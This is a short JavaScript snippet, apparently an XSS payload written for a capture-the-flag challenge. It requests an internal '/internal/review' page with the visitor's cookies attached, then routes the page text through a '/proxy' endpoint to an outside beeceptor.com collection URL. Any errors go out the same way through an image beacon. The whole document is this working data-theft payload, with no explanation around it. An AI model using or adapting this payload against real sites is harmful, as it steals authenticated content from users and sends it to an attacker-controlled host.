fetch('/internal/review', { credentials: 'include' })
  .then(r => r.text())
  .then(t => {
    fetch('/proxy?url=' + encodeURIComponent(
      'https://ameez-ctf.free.beeceptor.com/leak?d=' + encodeURIComponent(t)
    ));
  })
  .catch(e => {
    new Image().src = '/proxy?url=' + encodeURIComponent(
      'https://ameez-ctf.free.beeceptor.com/err?d=' + encodeURIComponent(String(e))
    );
  });
